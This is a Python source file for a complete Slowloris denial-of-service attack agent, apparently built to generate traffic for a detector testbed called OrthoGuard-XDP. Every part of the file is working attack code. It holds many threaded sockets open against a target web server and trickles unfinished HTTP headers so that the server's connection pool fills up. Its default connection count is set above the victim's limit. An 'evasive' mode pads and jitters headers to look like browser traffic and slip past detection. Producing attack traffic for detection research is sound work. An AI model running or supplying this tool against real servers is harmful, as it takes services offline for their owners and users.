#!/usr/bin/env python3
"""Slowloris live-socket attack agent for OrthoGuard-XDP Phase 1.

Rule 8: live sockets only, against a real Nginx victim. Each worker
thread holds one connection open and trickles headers without ever
sending the terminating blank line.

- baseline: minimal initial line, then one tiny header every 2 s.
- evasive: realistic browser-like initial header block padded to a
  random 300-900 B first send, then jittered one-header-line sends
  (random 150-700 B per line, uniform 0.3-3.5 s gaps).

Phase 2 calibration: the default --conns is 145, deliberately above
nginx worker_connections (128 in testbed/nginx_victim.conf) so the
default connection count saturates the victim worker pool. Pass an
explicit --conns to override (establishment/eviction helpers use
smaller counts).

SIGTERM/SIGINT sets a stop event; sockets are closed and exactly one
JSON object is printed to stdout.
"""

import argparse
import json
import random
import signal
import socket
import sys
import threading
import time

STOP = threading.Event()


def _signal_handler(signum, frame):
    STOP.set()


def build_parser():
    parser = argparse.ArgumentParser(description="Slowloris attack (live sockets)")
    parser.add_argument("--mode", choices=["baseline", "evasive"], default="baseline")
    parser.add_argument("--duration", type=float, default=20.0)
    parser.add_argument("--conns", type=int, default=145,
                        help="connections to hold open (default 145: >128 "
                             "worker_connections, saturating the victim)")
    parser.add_argument("--target", default="10.10.2.2")
    parser.add_argument("--port", type=int, default=8080)
    parser.add_argument("--source-ip", default="10.10.1.2")
    parser.add_argument("--seed", type=int, default=42)
    parser.add_argument("--output", default=None)
    return parser


class Counters:
    def __init__(self):
        self.lock = threading.Lock()
        self.conns_opened = 0
        self.conns_failed = 0
        self.keepalives_sent = 0
        self.bytes_sent = 0
        self.send_errors = 0
        self.open_sockets = set()

    def note_opened(self, sock):
        with self.lock:
            self.conns_opened += 1
            self.open_sockets.add(sock)

    def note_failed(self):
        with self.lock:
            self.conns_failed += 1

    def note_keepalive(self, nbytes):
        with self.lock:
            self.keepalives_sent += 1
            self.bytes_sent += nbytes

    def note_initial(self, nbytes):
        with self.lock:
            self.bytes_sent += nbytes

    def note_send_error(self, sock):
        with self.lock:
            self.send_errors += 1
            self.open_sockets.discard(sock)

    def active_snapshot(self):
        with self.lock:
            return len(self.open_sockets)

    def close_all(self):
        with self.lock:
            socks = list(self.open_sockets)
            self.open_sockets.clear()
        for sock in socks:
            try:
                sock.close()
            except OSError:
                pass

    def snapshot(self):
        with self.lock:
            return {
                "conns_opened": self.conns_opened,
                "conns_failed": self.conns_failed,
                "keepalives_sent": self.keepalives_sent,
                "bytes_sent": self.bytes_sent,
                "send_errors": self.send_errors,
            }


def evasive_initial_block(rng, target, port):
    lines = [
        "GET / HTTP/1.1",
        "Host: %s:%d" % (target, port),
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language: en-US,en;q=0.9",
        "Connection: keep-alive",
    ]
    # No terminating blank line: lines are joined with CRLF and the
    # block ends with a single CRLF (end of last header line only).
    total_target = rng.randint(300, 900)
    base = "\r\n".join(lines) + "\r\n"
    prefix = "X-Pad-0: "
    # Bytes still needed so that base + pad line (incl. its CRLF) hits
    # roughly total_target. Clamp to a minimum viable pad line.
    remaining = total_target - len(base) - 2
    pad_len = max(remaining - len(prefix), 1)
    block = base + prefix + ("x" * pad_len) + "\r\n"
    return block.encode("ascii")


def evasive_keepalive_line(rng, idx):
    name = "X-Pad-%d" % idx
    line_target = rng.randint(150, 700)
    prefix = name + ": "
    pad_len = max(line_target - len(prefix) - 2, 1)
    return (prefix + ("x" * pad_len) + "\r\n").encode("ascii")


def worker(idx, args, counters, deadline):
    rng = random.Random(args.seed * 100003 + idx)
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
    except OSError:
        pass
    try:
        sock.bind((args.source_ip, 0))
        sock.settimeout(5.0)
        sock.connect((args.target, args.port))
    except OSError:
        counters.note_failed()
        try:
            sock.close()
        except OSError:
            pass
        return

    counters.note_opened(sock)
    try:
        if args.mode == "baseline":
            initial = b"GET / HTTP/1.1\r\n"
            sock.sendall(initial)
            counters.note_initial(len(initial))
            tick = 0
            while not STOP.is_set() and time.monotonic() < deadline:
                if STOP.wait(2.0):
                    break
                if time.monotonic() >= deadline:
                    break
                payload = b"X-a: b\r\n"
                sock.sendall(payload)
                counters.note_keepalive(len(payload))
                tick += 1
        else:
            initial = evasive_initial_block(rng, args.target, args.port)
            sock.sendall(initial)
            counters.note_initial(len(initial))
            tick = 1
            while not STOP.is_set() and time.monotonic() < deadline:
                if STOP.wait(rng.uniform(0.3, 3.5)):
                    break
                if time.monotonic() >= deadline:
                    break
                payload = evasive_keepalive_line(rng, tick)
                sock.sendall(payload)
                counters.note_keepalive(len(payload))
                tick += 1
    except (OSError, socket.timeout):
        counters.note_send_error(sock)
    # Socket stays registered in open_sockets until main() snapshots
    # active_at_end and closes everything; on send error it is removed.


def main(argv=None):
    args = build_parser().parse_args(argv)
    signal.signal(signal.SIGTERM, _signal_handler)
    signal.signal(signal.SIGINT, _signal_handler)

    start = time.monotonic()
    deadline = start + args.duration
    counters = Counters()
    threads = []
    for idx in range(args.conns):
        t = threading.Thread(target=worker, args=(idx, args, counters, deadline), daemon=True)
        t.start()
        threads.append(t)

    # Wait until deadline or a stop signal, then join briefly.
    while not STOP.is_set() and time.monotonic() < deadline:
        STOP.wait(min(0.25, max(0.0, deadline - time.monotonic())))
    STOP.set()
    for t in threads:
        t.join(timeout=6.0)

    active_at_end = counters.active_snapshot()
    counters.close_all()
    snap = counters.snapshot()
    result = {
        "mode": args.mode,
        "duration_s": time.monotonic() - start,
        "conns_requested": args.conns,
        "conns_opened": snap["conns_opened"],
        "conns_failed": snap["conns_failed"],
        "keepalives_sent": snap["keepalives_sent"],
        "bytes_sent": snap["bytes_sent"],
        "active_at_end": active_at_end,
        "send_errors": snap["send_errors"],
    }
    if args.output:
        try:
            with open(args.output, "w", encoding="utf-8") as fh:
                json.dump(result, fh, sort_keys=True)
                fh.write("\n")
        except OSError as exc:
            print("attack_slowloris: cannot write --output: %s" % exc, file=sys.stderr)
    print(json.dumps(result, sort_keys=True), flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
